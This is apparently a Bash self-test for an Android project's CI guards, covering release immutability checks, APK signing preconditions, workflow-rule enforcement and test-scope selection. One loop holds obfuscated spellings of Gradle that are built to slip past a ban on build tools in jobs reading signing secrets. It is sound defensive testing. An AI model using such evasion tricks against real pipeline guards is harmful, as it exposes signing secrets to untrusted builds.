echo image >"$ndir/sdk/ndk/$ndk_version/image-copy"
expect_pass "install-ndk.sh over the runner image's NDK" ndk_with "$ndir/install-ndk.sh"
[ ! -e "$ndir/sdk/ndk/$ndk_version/image-copy" ] || fail "install-ndk.sh kept the runner image's NDK instead of replacing it"
fake_ndk 30.0.16248370
expect_fail "install-ndk.sh with an archive of another revision" ndk_with "$ndir/install-ndk.sh"

# --- check-published-release.sh (#3827), against a stub gh that returns one release. It passes only for a published, immutable release
# whose assets are exactly the given files with their SHA-256. It deletes a release that is mutable or holds other assets, and deletes
# nothing when it cannot read the release, the release is a draft or an asset has no digest.
pdir=$work/published
mkdir -p "$pdir/bin" "$pdir/dist"
cat >"$pdir/bin/gh" <<'GH'
#!/usr/bin/env bash
echo "$*" >>"$PUBLISHED_LOG"
if [ "$1" = api ]; then
    [ -s "$PUBLISHED_RELEASE" ] && cat "$PUBLISHED_RELEASE"
    exit
fi
GH
chmod +x "$pdir/bin/gh"
printf apk >"$pdir/dist/app.apk"
printf sums >"$pdir/dist/SHA256SUMS"
apk_sha=sha256:$(sha256sum "$pdir/dist/app.apk" | cut -d ' ' -f 1)
sums_sha=sha256:$(sha256sum "$pdir/dist/SHA256SUMS" | cut -d ' ' -f 1)
published() {
    # published <release JSON>: the stub returns it, then the check runs for the two files.
    printf '%s' "$1" >"$pdir/release.json"
    : >"$pdir/gh.log"
    env PATH="$pdir/bin:$PATH" PUBLISHED_LOG="$pdir/gh.log" PUBLISHED_RELEASE="$pdir/release.json" GH_REPO=o/r TAG=lumio-v9.9.9 \
        bash scripts/ci/check-published-release.sh "$pdir/dist/app.apk" "$pdir/dist/SHA256SUMS"
}
deleted() { grep -qx 'release delete lumio-v9.9.9 --yes' "$pdir/gh.log"; }
release_ok='{"draft": false, "immutable": true, "assets": [{"name": "app.apk", "digest": "'$apk_sha'"}, {"name": "SHA256SUMS", "digest": "'$sums_sha'"}]}'
expect_pass "an immutable release with the verified files" published "$release_ok"
! deleted || fail "check-published-release.sh deleted a good release"
for change in 's/"immutable": true/"immutable": false/' 's/"immutable": true, //' "s/$apk_sha/sha256:$(printf '%064d' 0)/" \
    's/]}$/, {"name": "extra.apk", "digest": "sha256:00"}]}/' 's/, {"name": "SHA256SUMS"[^}]*}//'; do
    expect_fail "a published release changed by $change" published "$(sed "$change" <<<"$release_ok")"
    deleted || fail "check-published-release.sh did not delete a published release changed by $change"
done
for change in 's/"draft": false/"draft": true/' "s/\"$sums_sha\"/null/" 's/.*//'; do
    expect_fail "a release changed by $change" published "$(sed "$change" <<<"$release_ok")"
    ! deleted || fail "check-published-release.sh deleted a release it could not check ($change)"
done

# --- The required check pr-ok must never end as skipped: it runs with if: always(), needs both gate jobs and passes only when both
# succeed, and no closed pull request type, which writes a skipped pr-ok onto the head commit of a closed or merged pull request (#1604).
mutate ci.yml '.jobs."pr-ok".if = "github.event.action != '"'"'closed'"'"'"'
expect_environment_error "pr-ok with a job-level if" 'pr-ok must have exactly'
mutate ci.yml '.jobs."pr-ok".if = "github.event_name == '"'"'push'"'"'"'
expect_environment_error "pr-ok with another job-level if" 'pr-ok must have exactly'
mutate ci.yml '.jobs."pr-ok".needs = ["checks"]'
expect_environment_error "pr-ok that needs only checks" 'need exactly checks and tests'
mutate ci.yml '.jobs."pr-ok".steps += [{"name": "Extra", "run": "true"}]'
expect_environment_error "pr-ok with a second step" 'exactly one step'
mutate ci.yml '.jobs."pr-ok".steps[0].run = "exit 0"'
expect_environment_error "a pr-ok step that passes whatever the gate results" 'only for success and success'
mutate ci.yml '.jobs.checks.if = "always()"'
expect_environment_error "a checks job with a job-level if" 'checks has a job-level if'
mutate ci.yml '.jobs.tests."continue-on-error" = true'
expect_environment_error "a tests job with continue-on-error" 'tests job sets continue-on-error'
mutate ci.yml '.jobs.tests.strategy.matrix.part = [1, 2, 3]'
expect_environment_error "a tests matrix that is not parts 1 and 2" 'matrix of exactly part'
mutate ci.yml 'del(.jobs.tests.steps[] | select(.id == "scope"))'
expect_environment_error "tests without its own scope step" 'tests has no scope step'
mutate ci.yml '.on.pull_request.types += ["closed"]'
expect_environment_error "a closed pull request type in ci.yml" 'closed'
mutate ci.yml 'del(.jobs."pr-ok")'
expect_environment_error "ci.yml without the pr-ok job" 'no pr-ok job'

# --- The Kani scope step fails closed (#2596): a scope script that fails, or prints anything but true or false, runs Kani.
decide=$work/decide-step.sh
yq -r '.jobs.checks.steps[] | select(.id == "kani-scope") | .run' "$root/.github/workflows/ci.yml" >"$decide" 2>/dev/null || : >"$decide"
scope_answer() {
    # scope_answer <script body>: the value the decide step writes when scripts/ci/islands-needed.sh runs this body.
    rm -rf "$work/scope" && mkdir -p "$work/scope/scripts/ci"
    printf '#!/usr/bin/env bash\n%s\n' "$1" >"$work/scope/scripts/ci/islands-needed.sh"
    chmod +x "$work/scope/scripts/ci/islands-needed.sh"
    : >"$work/scope/output"
    (cd "$work/scope" && BASE_SHA=0123 GITHUB_OUTPUT="$work/scope/output" bash -e "$decide" >/dev/null 2>&1) || true
    sed -n 's/^islands=//p' "$work/scope/output"
}
[ "$(scope_answer 'echo false')" = false ] || fail "the decide step did not write false for a false scope answer"
[ "$(scope_answer 'echo true')" = true ] || fail "the decide step did not write true for a true scope answer"
[ "$(scope_answer 'exit 3')" = true ] || fail "the decide step did not run Kani when the scope script failed"
[ "$(scope_answer 'echo maybe')" = true ] || fail "the decide step did not run Kani for an answer other than true or false"
# --- check_ci requires the Kani scope step and the Kani step in checks (#2596).
mutate ci.yml '.jobs.checks.steps |= map(select(.id != "kani-scope"))'
expect_environment_error "checks without the kani-scope step" 'kani-scope'
mutate ci.yml '.jobs.checks.steps |= map(select(.run != "scripts/ci/run-step.sh kani"))'
expect_environment_error "checks without the Kani step" 'run-step.sh kani'
mutate ci.yml '(.jobs.checks.steps[] | select(.run == "scripts/ci/run-step.sh kani") | .continue-on-error) = true'
expect_environment_error "a continue-on-error on the Kani step of checks (#2608)" 'continue-on-error'
mutate ci.yml '(.jobs.checks.steps[] | select(.run == "scripts/ci/run-step.sh kani") | .if) = "always()"'
expect_environment_error "a Kani step of checks that is not gated by the kani-scope output (#2608)" 'kani-scope output'
mutate ci.yml '(.jobs."pr-ok" | .continue-on-error) = true'
expect_environment_error "a continue-on-error on the pr-ok job (#2608)" 'continue-on-error'

# --- The Gradle ban in a job that reads a signing secret matches the word as a token, not as a substring (#1532).
# Each of these hides Gradle behind quoting, a backslash or an invisible character; the steps are the real ones, so only the ban can reject them.
for hidden in './gr""adlew :app:assembleRelease' "./gr''adlew" './gr\adlew' './gradlew' 'gradle build' 'g"r"adle' $'./gradle\xe2\x80\x8bw'; do
    HIDDEN="sign lensly $hidden" mutate release.yml '.jobs.sign_lensly.name = strenv(HIDDEN)'
    expect_environment_error "a sign job that names Gradle as: $hidden" 'runs Gradle'
done
for word in 'gradlefree' 'upgradle' 'degradlew' 'gradle_free'; do
    HIDDEN="sign lensly $word" mutate release.yml '.jobs.sign_lensly.name = strenv(HIDDEN)'
    expect_pass "a sign job whose name has a word that only contains gradle: $word" guard_with
done

# --- sign-release.sh: the hash check, the secrets check and the version-code check come before anything is signed.
signer=$root/scripts/ci/sign-release.sh
sdir=$work/sign
rm -rf "$sdir"
# The tools sit in the build-tools folder of the version release.yml pins, under a fake SDK (#3826).
bt_version=$(yq '.env.ANDROID_BUILD_TOOLS_VERSION' .github/workflows/release.yml)
tools_dir=$sdir/sdk/build-tools/$bt_version
mkdir -p "$sdir/unsigned" "$tools_dir" "$sdir/tmp"
printf 'apk bytes' >"$sdir/unsigned/lensly.apk"
good_sha=$(sha256sum "$sdir/unsigned/lensly.apk" | cut -d' ' -f1)
cat >"$tools_dir/aapt2" <<'STUB'
#!/usr/bin/env bash
echo "package: name='app.lensly' versionCode='$FAKE_VERSION_CODE' versionName='1.0.0' platformBuildVersionName='15'"
STUB
cat >"$tools_dir/zipalign" <<'STUB'
#!/usr/bin/env bash
cp "$5" "$6"
STUB
cat >"$tools_dir/apksigner" <<'STUB'
#!/usr/bin/env bash
[ "${KEYSTORE_PASS:-}" = secret ] || exit 3
while [ $# -gt 1 ]; do [ "$1" = --out ] && out=$2; shift; done
cp "$1" "$out"
STUB
chmod +x "$tools_dir/"*
sign_with() {
    # sign_with <expected sha> <version code> <keystore b64> <password>; SIGN_BT names another build-tools version.
    (cd "$sdir" && rm -rf signed && env APP=lensly EXPECTED_SHA256="$1" FAKE_VERSION_CODE="$2" KEYSTORE_B64="$3" KEYSTORE_PASS="$4" \
        ANDROID_HOME="$sdir/sdk" ANDROID_BUILD_TOOLS_VERSION="${SIGN_BT:-$bt_version}" RUNNER_TEMP="$sdir/tmp" bash "$signer")
}
keystore_b64=$(printf 'keystore bytes' | base64)
expect_fail "an APK whose SHA-256 differs from the build job's" sign_with "$(printf %064d 0)" 7 "$keystore_b64" secret
expect_fail "an empty expected SHA-256" sign_with "" 7 "$keystore_b64" secret
expect_fail "a missing keystore secret" sign_with "$good_sha" 7 "" secret
expect_fail "a missing keystore password" sign_with "$good_sha" 7 "$keystore_b64" ""
expect_fail "version code 1" sign_with "$good_sha" 1 "$keystore_b64" secret
expect_fail "no version code" sign_with "$good_sha" "" "$keystore_b64" secret
expect_pass "an APK that matches its hash, with version code 7" sign_with "$good_sha" 7 "$keystore_b64" secret
[ -f "$sdir/signed/lensly.apk" ] || fail "sign-release.sh wrote no signed/lensly.apk"
# The pinned build-tools only (#3826): a newer version whose tools fail must not be used, and a version the runner image lacks fails
# with an error that names it.
newer_tools=$sdir/sdk/build-tools/99.0.0
mkdir -p "$newer_tools"
for tool in aapt2 zipalign apksigner; do printf '#!/usr/bin/env bash\nexit 9\n' >"$newer_tools/$tool"; done
chmod +x "$newer_tools/"*
expect_pass "signing with the pinned build-tools while a newer version is installed" sign_with "$good_sha" 7 "$keystore_b64" secret
if output=$(SIGN_BT=98.0.0 sign_with "$good_sha" 7 "$keystore_b64" secret 2>&1); then fail "sign-release.sh signed without the pinned build-tools"
elif ! grep -q 'build-tools 98.0.0 .* is not installed' <<<"$output"; then fail "sign-release.sh without the pinned build-tools failed for another reason: $output"; fi
if output=$(SIGN_BT=latest sign_with "$good_sha" 7 "$keystore_b64" secret 2>&1); then fail "sign-release.sh signed with a build-tools pin that is not one version"
elif ! grep -q "is 'latest', not one exact build-tools version" <<<"$output"; then fail "sign-release.sh with a build-tools pin that is not one version failed for another reason: $output"; fi
rm -rf "$newer_tools"

# --- run-step.sh require_unit_tests: the function is copied out of the script, so the self-test checks the code CI runs (#1625).
units=$work/units
unit_tree() {
    # unit_tree <path>...: a fresh tree holding one empty file at each path.
    local path
    rm -rf "$units"
    for path in "$@"; do
        mkdir -p "$units/$(dirname "$path")"
        echo 'class Stub' >"$units/$path"
    done
}
sed -n '/^require_unit_tests() {/,/^}/p' "$root/scripts/ci/run-step.sh" >"$work/require_unit_tests.sh"
units_guard() { (cd "$units" && . "$work/require_unit_tests.sh" && require_unit_tests); }
unit_tree app/src/test/java/AppTest.kt lumio/src/test/java/LumioTest.kt shared/src/test/resources/SharedTest.kt vault/src/test/java/VaultTest.kt \
    vault-gate/src/test/java/GateTest.kt
expect_fail "a module whose only *Test.kt is under src/test/resources" units_guard
unit_tree app/src/test/java/AppTest.kt lumio/src/test/java/LumioTest.kt shared/src/test/java/SharedTest.kt vault/src/test/java/VaultTest.kt \
    vault-gate/src/test/java/GateTest.kt
expect_pass "a *Test.kt under src/test/java in every module" units_guard
unit_tree app/src/test/kotlin/AppTest.kt lumio/src/test/java/LumioTest.kt shared/src/test/java/SharedTest.kt vault/src/test/java/VaultTest.kt \
    vault-gate/src/test/java/GateTest.kt
expect_pass "a *Test.kt under src/test/kotlin" units_guard
unit_tree app/src/test/java/AppTest.kt lumio/src/test/java/LumioTest.kt shared/src/test/java/SharedTest.kt vault-gate/src/test/java/GateTest.kt
expect_fail "no *Test.kt under vault" units_guard
unit_tree app/src/test/java/AppTest.kt lumio/src/test/java/LumioTest.kt shared/src/test/java/SharedTest.kt vault/src/test/java/VaultTest.kt
expect_fail "no *Test.kt under vault-gate" units_guard
unit_tree lumio/src/test/java/LumioTest.kt shared/src/test/java/SharedTest.kt vault/src/test/java/VaultTest.kt vault-gate/src/test/java/GateTest.kt
mkdir -p "$units/app/src/test/java/AppTest.kt"
expect_fail "a directory named *Test.kt and no file under app" units_guard
# run_unit must call the guard, or the unit step runs Gradle with no check (#1632). The copy with the call removed must be rejected.
unit_calls_guard() {
    sed -n '/^run_unit() {/,/^}/p' "$1" | grep -q '^    require_unit_tests$' || {
        echo "error: run_unit does not call require_unit_tests" >&2
        return 1
    }
}
sed '/^    require_unit_tests$/d' "$root/scripts/ci/run-step.sh" >"$work/run-step-no-guard.sh"
# run_selected (the pull request path) must call the guard too, or a tree whose :vault tests were deleted passes pr-ok (#2620).
selected_calls_guard() {
    sed -n '/^run_selected() {/,/^}/p' "$1" | grep -q '^    require_unit_tests$' || {
        echo "error: run_selected does not call require_unit_tests" >&2
        return 1
    }
}
sed '/^run_selected() {/,/^}/{/^    require_unit_tests$/d;}' "$root/scripts/ci/run-step.sh" >"$work/run-step-no-selected-guard.sh"
expect_pass "run_selected calls require_unit_tests" selected_calls_guard "$root/scripts/ci/run-step.sh"
expect_fail "run_selected without the require_unit_tests call" selected_calls_guard "$work/run-step-no-selected-guard.sh"
expect_pass "run_unit calls require_unit_tests" unit_calls_guard "$root/scripts/ci/run-step.sh"
expect_fail "run_unit without the require_unit_tests call" unit_calls_guard "$work/run-step-no-guard.sh"

# --- check-touches-lensly.py: a pull request that changes code shipped in Lensly needs the label touches-lensly; a failed diff or label read fails it.
touches=$root/scripts/ci/check-touches-lensly.py
tl=$work/touches
mkdir -p "$tl/bin"
cat >"$tl/bin/gh" <<'STUB'
#!/usr/bin/env bash
# The labels of the pull request (STUB_LABELS, space separated), for the labels call of owner/repo pull request 7 only; TL_STUB_FAIL=1 fails the call.
[ "${TL_STUB_FAIL:-0}" = 1 ] && exit 1
case "$*" in
    "api --paginate repos/owner/repo/issues/7/labels --jq .[].name") ;;
    *) exit 1 ;;
esac
printf '%s\n' ${STUB_LABELS:-}
STUB
chmod +x "$tl/bin/gh"
touches_n=0
touches_case() {
    # touches_case <name> <0 or 1: the exit status the check must give> <labels> <change>...: one commit on top of a base that holds
    # shared/src/main/kotlin/p/Money.kt. A change is a path (created or changed) or old>new (git mv).
    local name=$1 want=$2 labels=$3 repo base out code spec
    shift 3
    repo=$tl/case-$((++touches_n))
    git init -q "$repo"
    mkdir -p "$repo/shared/src/main/kotlin/p"
    echo base >"$repo/shared/src/main/kotlin/p/Money.kt"
    git -C "$repo" add -A
    git -C "$repo" -c user.name=selftest -c user.email=selftest@example.com -c commit.gpgsign=false commit -q -m base
    base=$(git -C "$repo" rev-parse HEAD)
    for spec in "$@"; do
        case "$spec" in
            *'>'*)
                mkdir -p "$repo/$(dirname "${spec#*>}")"
                git -C "$repo" mv "${spec%%>*}" "${spec#*>}" ;;
            *)
                mkdir -p "$repo/$(dirname "$spec")"
                echo change >"$repo/$spec"
                git -C "$repo" add -- "$spec" ;;
        esac
    done
    git -C "$repo" -c user.name=selftest -c user.email=selftest@example.com -c commit.gpgsign=false commit -q -m change
    out=$(env PATH="$tl/bin:$PATH" GITHUB_EVENT_NAME=pull_request GITHUB_REPOSITORY=owner/repo PR_NUMBER=7 GH_TOKEN=test \
        STUB_LABELS="$labels" TL_STUB_FAIL="${TL_STUB_FAIL:-0}" python3 -I "$touches" --base "$base" --root "$repo" 2>&1) && code=0 || code=$?
    if [ "$want" = 0 ]; then
        [ "$code" = 0 ] || fail "check-touches-lensly.py rejected $name: $out"
    else
        { [ "$code" = 1 ] && grep -q 'error:' <<<"$out"; } || fail "check-touches-lensly.py accepted $name (exit $code): $out"
    fi
}
touches_case "a shared source with no label" 1 "" shared/src/main/kotlin/p/Codec.kt
touches_case "a shared source with the label" 0 "area:ci touches-lensly" shared/src/main/kotlin/p/Codec.kt
for path in app/build.gradle.kts app/src/main/AndroidManifest.xml vault/src/main/kotlin/V.kt vault-gate/src/main/kotlin/G.kt \
    abi/src/main/kotlin/A.kt core/model/src/main/kotlin/M.kt core/model/build.gradle.kts chains/evm/common/src/main/kotlin/C.kt \
    chains/solana/signer/build.gradle.kts islands/src/fee.rs islands/Cargo.toml islands/Cargo.lock; do
    touches_case "the protected $path" 1 "" "$path"
done
touches_case "lumio, wallet, template, test and other files" 0 "" lumio/src/main/kotlin/L.kt lumio-gate/src/main/kotlin/G.kt \
    chains/bitcoin/wallet/src/main/kotlin/W.kt chains/_template/common/src/main/kotlin/T.kt chains/_template/signer/build.gradle.kts \
    shared/src/test/kotlin/p/MoneyTest.kt vault/src/androidTest/kotlin/V.kt core/model/src/testFixtures/kotlin/F.kt \
    chains/evm/common/src/test/kotlin/C.kt app/proguard-rules.pro islands/lean/Alone.lean islands/build.gradle.kts \
    docs/a.md scripts/ci/x.sh README.md
touches_case "a rename out of shared/src" 1 "" "shared/src/main/kotlin/p/Money.kt>lumio/src/main/kotlin/p/Money.kt"
TL_STUB_FAIL=1 touches_case "a protected source with unreadable labels" 1 "touches-lensly" shared/src/main/kotlin/p/Codec.kt
TL_STUB_FAIL=1 touches_case "a lumio source with unreadable labels" 1 "touches-lensly" lumio/src/main/kotlin/L.kt
expect_fail "an unreadable diff" env PATH="$tl/bin:$PATH" GITHUB_EVENT_NAME=pull_request GITHUB_REPOSITORY=owner/repo PR_NUMBER=7 GH_TOKEN=test \
    python3 -I "$touches" --base 0000000000000000000000000000000000000001 --root "$tl/case-1"
expect_pass "a push is not checked" env GITHUB_EVENT_NAME=push python3 -I "$touches" --base 0000000000000000000000000000000000000001 --root "$tl/case-1"
# The base the event records can be older than the master that the pull request's merge commit holds.
tl_git() {
    git -C "$tl/moved" -c user.name=selftest -c user.email=selftest@example.com -c commit.gpgsign=false "$@"
}
tl_commit() {
    mkdir -p "$tl/moved/$(dirname "$1")"
    echo change >"$tl/moved/$1"
    tl_git add -- "$1"
    tl_git commit -q -m "$1"
}
git init -q "$tl/moved"
tl_commit README.md
tl_stale=$(tl_git rev-parse HEAD)
tl_git checkout -q -b master-moved
tl_commit vault/src/main/kotlin/Master.kt
tl_master=$(tl_git rev-parse HEAD)
moved_case() {
    # moved_case <name> <0 or 1: the exit status> <protected files listed, space separated> <path the pull request changes> [<--head value>]
    local name=$1 want=$2 listed=$3 head out code
    tl_git checkout -q -B pr "$tl_stale"
    tl_commit "$4"
    head=$(tl_git rev-parse HEAD)
    tl_git checkout -q --detach "$tl_master"
    tl_git merge -q --no-ff -m merge "$head"
    out=$(env PATH="$tl/bin:$PATH" GITHUB_EVENT_NAME=pull_request GITHUB_REPOSITORY=owner/repo PR_NUMBER=7 GH_TOKEN=test \
        STUB_LABELS="" python3 -I "$touches" --base "$tl_stale" --head "${5-$head}" --root "$tl/moved" 2>&1) && code=0 || code=$?
    { [ "$code" = "$want" ] && [ "$(sed -n 's/^  //p' <<<"$out" | tr '\n' ' ')" = "${listed:+$listed }" ]; } ||
        fail "check-touches-lensly.py on $name (exit $code): $out"
}
moved_case "a lumio change after master moved" 0 "" lumio/src/main/kotlin/L.kt
moved_case "a protected change after master moved" 1 shared/src/main/kotlin/p/Pr.kt shared/src/main/kotlin/p/Pr.kt
# A merge commit whose second parent is not the named head is not trusted: the recorded base stays, which only widens the diff.
moved_case "a merge commit of another head" 1 vault/src/main/kotlin/Master.kt lumio/src/main/kotlin/L.kt "$tl_stale"
moved_case "no head named" 1 vault/src/main/kotlin/Master.kt lumio/src/main/kotlin/L.kt ""
# A checkout of the head itself, when the head merges master into the branch: its first parent would hide the pull request's files.
tl_git checkout -q -B pr "$tl_stale"
tl_commit shared/src/main/kotlin/p/Pr.kt
tl_git merge -q --no-ff -m update "$tl_master"
expect_fail "a head that is itself a merge commit" env PATH="$tl/bin:$PATH" GITHUB_EVENT_NAME=pull_request GITHUB_REPOSITORY=owner/repo PR_NUMBER=7 \
    GH_TOKEN=test python3 -I "$touches" --base "$tl_stale" --head "$(tl_git rev-parse HEAD)" --root "$tl/moved"
# --- scope.py: a pull request runs only what its changed files select, and everything when the answer cannot be trusted.
scope=$root/scripts/ci/scope.py
tree=$work/scope-tree
mkdir -p "$tree/app/src/main/java/q" "$tree/app/src/test/java/q" "$tree/lib/src/main/kotlin/p" "$tree/lib/src/test/kotlin/p" \
    "$tree/lib/src/test/resources" "$tree/core/leaf/src/main/kotlin/r" "$tree/islands/lean" "$tree/islands/src"
printf 'include(":app")\ninclude(":lib")\ninclude(":core:leaf")\n' >"$tree/settings.gradle.kts"
printf 'plugins { id("com.android.application") }\ndependencies { implementation(project(":lib")) }\n' >"$tree/app/build.gradle.kts"
printf 'dependencies { api(project(":core:leaf")) }\n' >"$tree/lib/build.gradle.kts"
: >"$tree/core/leaf/build.gradle.kts"
printf 'package r\nclass Leaf\n' >"$tree/core/leaf/src/main/kotlin/r/Leaf.kt"
printf 'package p\nclass Money\n' >"$tree/lib/src/main/kotlin/p/Money.kt"
printf 'package p\nclass MoneyTest {\n    @Test fun adds() { Money() }\n}\n' >"$tree/lib/src/test/kotlin/p/MoneyTest.kt"
printf 'package p\nclass VectorTest {\n    @Test fun reads() { open("vectors.json") }\n}\n' >"$tree/lib/src/test/kotlin/p/VectorTest.kt"
: >"$tree/lib/src/test/resources/vectors.json"
printf 'package q\nclass Screen\n' >"$tree/app/src/main/java/q/Screen.kt"
printf 'package q\nobject Fixtures { val money = p.Money() }\n' >"$tree/app/src/test/java/q/Fixtures.kt"
printf 'package q\nclass ScreenTest {\n    @Test fun shows() { Fixtures.money }\n}\n' >"$tree/app/src/test/java/q/ScreenTest.kt"
printf 'package q\nclass PlainTest {\n    @Test fun passes() {}\n}\n' >"$tree/app/src/test/java/q/PlainTest.kt"
printf 'package q\nclass HomeScreenshotTest {\n    @Test fun draws() { Screen() }\n}\n' >"$tree/app/src/test/java/q/HomeScreenshotTest.kt"
printf 'package p\nclass Codec { fun encode() = 1 }\n' >"$tree/lib/src/main/kotlin/p/Codec.kt"
printf 'package p\nclass Session { val codec = Codec() }\n' >"$tree/lib/src/main/kotlin/p/Session.kt"
printf 'package p\nclass SessionTest {\n    @Test fun opens() { Session() }\n}\n' >"$tree/lib/src/test/kotlin/p/SessionTest.kt"
printf 'package q\nclass BackupTest {\n    @Test fun names() { "backup_rules.xml" }\n}\n' >"$tree/app/src/test/java/q/BackupTest.kt"
mkdir -p "$tree/app/src/main/res/xml"
: >"$tree/app/src/main/res/xml/backup_rules.xml"
: >"$tree/app/src/main/res/xml/other_rules.xml"
printf 'def pins := [("../lib/src/main/kotlin/p/Money.kt", "class Money")]\n' >"$tree/islands/lean/Pinned.lean"
printf 'theorem t : True := trivial\n' >"$tree/islands/lean/Alone.lean"
expect_scope() {
    # expect_scope <name> <key=value expected among the answers, "&" between several> <changed file>...
    local name=$1 want=$2 got line
    shift 2
    got=$(printf '%s\n' "$@" | python3 -I "$scope" --root "$tree" --files 2>/dev/null) || fail "scope.py failed for $name"
    while IFS= read -r line; do
        grep -qxF -- "$line" <<<"$got" || fail "scope.py did not answer '$line' for $name; it said: $(tr '\n' ' ' <<<"$got")"
    done < <(tr '&' '\n' <<<"$want")
}
expect_scope "Markdown, docs and changelog only" 'gradle=none&gradle_args=&lean_run=false&selftest=false&guards=mnemonics&wrapper=false&deps=false&fuzz=false&manifest=false' \
    docs/testing/guideline.md CHANGELOG-lensly.md changelog.d/lensly/x.md lib/README.md
expect_scope "a source of :lib" 'gradle=selected&gradle_args=:app:testDebugUnitTest --tests q.ScreenTest --fail-fast :lib:test --tests p.MoneyTest --fail-fast&lean=Pinned.lean&lean_run=true&selftest=false' \
    docs/a.md lib/src/main/kotlin/p/Money.kt
expect_scope "a changed test class" 'gradle=selected&gradle_args=:app:testDebugUnitTest --tests q.PlainTest --fail-fast&lean_run=false' app/src/test/java/q/PlainTest.kt
expect_scope "a test resource" 'gradle_args=:lib:test --tests p.VectorTest --fail-fast' lib/src/test/resources/vectors.json
expect_scope "a source no test names" 'gradle=selected&gradle_args=:app:compileDebugUnitTestKotlin :core:leaf:classes :lib:testClasses' core/leaf/src/main/kotlin/r/Leaf.kt
expect_scope "a source only a pixel test names" 'gradle=selected&gradle_args=:app:compileDebugUnitTestKotlin' app/src/main/java/q/Screen.kt
expect_scope "a module build file" 'gradle=selected&gradle_args=:app:compileDebugUnitTestKotlin :lib:test --fail-fast&manifest=true&deps=true&guards=mnemonics chains-dependencies dependency-verification' lib/build.gradle.kts
expect_scope "a resource value of :app" 'gradle_args=:app:testDebugUnitTest --fail-fast' app/src/main/res/values/strings.xml
expect_scope "a drawable of :app" 'gradle_args=:app:compileDebugUnitTestKotlin' app/src/main/res/drawable/icon.xml
expect_scope "a backup rule that a test names (#2607)" 'gradle_args=:app:testDebugUnitTest --tests q.BackupTest --fail-fast' app/src/main/res/xml/backup_rules.xml
expect_scope "a resource xml no test names runs its module (#2607)" 'gradle_args=:app:testDebugUnitTest --fail-fast' app/src/main/res/xml/other_rules.xml
expect_scope "the own file of an island runs its nightly harnesses of at most 240 s (#2615, #2616)" 'kani_own=fee' islands/src/fee.rs
expect_scope "a source that a test of its module reaches through a caller (#2619)" 'gradle_args=:app:compileDebugUnitTestKotlin :lib:test --tests p.SessionTest --fail-fast' lib/src/main/kotlin/p/Codec.kt
expect_scope "an androidTest source" 'gradle=none' app/src/androidTest/java/q/DeviceTest.kt
expect_scope "a Lean file" 'gradle=none&lean=Alone.lean&lean_run=true' islands/lean/Alone.lean
expect_scope "a guard script" 'gradle=none&selftest=true&lean_run=false' scripts/ci/check-mnemonics.sh
expect_scope "the CMakeLists.txt whose flags the release rebuild needs selects the workflow guard (#1944)" 'guards=mnemonics brotli workflow-guards dependency-verification&selftest=false' app/src/main/cpp/CMakeLists.txt
expect_scope "an app build file, whose ndkVersion install-ndk.sh records, selects the workflow guard (#3826)" 'guards=mnemonics chains-dependencies workflow-guards dependency-verification&selftest=false' lumio/build.gradle.kts
expect_scope "the version catalog" 'gradle=full&manifest=true&fuzz=true&deps=true&selftest=false' gradle/libs.versions.toml
expect_scope "the wrapper" 'gradle=full&wrapper=true' gradle/wrapper/gradle-wrapper.jar
expect_scope "a licence file" 'gradle=full' licenses/THIRD-PARTY-NOTICES.txt
for gate in .github/workflows/ci.yml scripts/ci/run-step.sh scripts/ci/scope.py; do
    expect_scope "the gate file $gate" 'gradle=full&lean_run=true&lean=&selftest=true&guards_run=true&manifest=true&fuzz=true&wrapper=true' docs/a.md "$gate"
done
expect_scope "an empty list" 'gradle=full&lean_run=true&selftest=true'
expect_scope "an empty line" 'gradle=full&lean_run=true&selftest=true' ""
grep -qx 'gradle=full' <<<"$(python3 -I "$scope" --base 0000000000000000000000000000000000000001 2>/dev/null)" || fail "scope.py did not run everything when the diff failed"
grep -qx 'gradle=full' <<<"$(python3 -I "$scope" --base "" 2>/dev/null)" || fail "scope.py did not run everything with no base commit"
grep -qx 'gradle=full' <<<"$(python3 -I "$scope" --root "$work/no-such-tree" --files 2>/dev/null <<<"app/src/main/java/q/Screen.kt")" || fail "scope.py did not run everything when it could not read the tree"
# The real tree: Markdown selects no build, test or proof, and a module's test class selects that module's test task.
real=$(printf '%s\n' README.md docs/testing/guideline.md | python3 -I "$scope" --files 2>/dev/null)
grep -qx 'gradle=none' <<<"$real" && grep -qx 'lean_run=false' <<<"$real" && grep -qx 'selftest=false' <<<"$real" || fail "scope.py selected a build, a proof or the self-test for a Markdown-only change of the real tree"
real_test=$(cd "$root" && find vault/src/test -name '*Test.kt' | sort | head -n 1)
grep -q '^gradle_args=:vault:testDebugUnitTest --tests [A-Za-z0-9_.]* --fail-fast$' <<<"$(python3 -I "$scope" --files 2>/dev/null <<<"$real_test")" || fail "scope.py did not select the :vault test task for $real_test"
# A test that reads files by path names no declaration of them, so a changed file that it reads selects it: by a literal path out of its
# module or into a source set, and, for a shipped source, by holding the repository root and scanning the tree.
mkdir -p "$tree/lib/src/main/kotlin/scan" "$tree/lib/src/main/assets" "$tree/app/src/main/java/scan" "$tree/data" "$tree/tool/src/main/kotlin/t"
printf 'include(":tool")\n' >>"$tree/settings.gradle.kts"
: >"$tree/tool/build.gradle.kts"
: >"$tree/lib/src/main/kotlin/scan/Scanned.kt"
: >"$tree/lib/src/main/assets/list.json"
: >"$tree/app/src/main/java/scan/Own.kt"
: >"$tree/data/pins.json"
printf 'package t\nclass Tool\n' >"$tree/tool/src/main/kotlin/t/Tool.kt"
printf 'package q\nclass PathTest {\n    @Test fun reads() { File("../lib/src/main/kotlin/scan").walk() }\n}\n' >"$tree/app/src/test/java/q/PathTest.kt"
printf 'package q\nobject Assets { fun read(path: String) = File("../lib/src/main/assets/$path") }\n' >"$tree/app/src/test/java/q/Assets.kt"
printf 'package q\nclass AssetTest {\n    @Test fun reads() { Assets.read("list.json") }\n}\n' >"$tree/app/src/test/java/q/AssetTest.kt"
printf 'package q\nclass OwnTest {\n    @Test fun reads() { File("src/main/java/scan").walk() }\n}\n' >"$tree/app/src/test/java/q/OwnTest.kt"
printf 'package q\nclass PinTest {\n    @Test fun reads() { File("../data/pins.json") }\n}\n' >"$tree/app/src/test/java/q/PinTest.kt"
expect_scope "a source that a test of another module reads by path" 'gradle_args=:lib:testClasses :app:testDebugUnitTest --tests q.PathTest --fail-fast' \
    lib/src/main/kotlin/scan/Scanned.kt
expect_scope "an asset that a test of another module reads through a helper" 'gradle_args=:lib:test --fail-fast :app:testDebugUnitTest --tests q.AssetTest --fail-fast' \
    lib/src/main/assets/list.json
expect_scope "a source that a test of its module reads by path" 'gradle_args=:app:testDebugUnitTest --tests q.OwnTest --fail-fast' app/src/main/java/scan/Own.kt
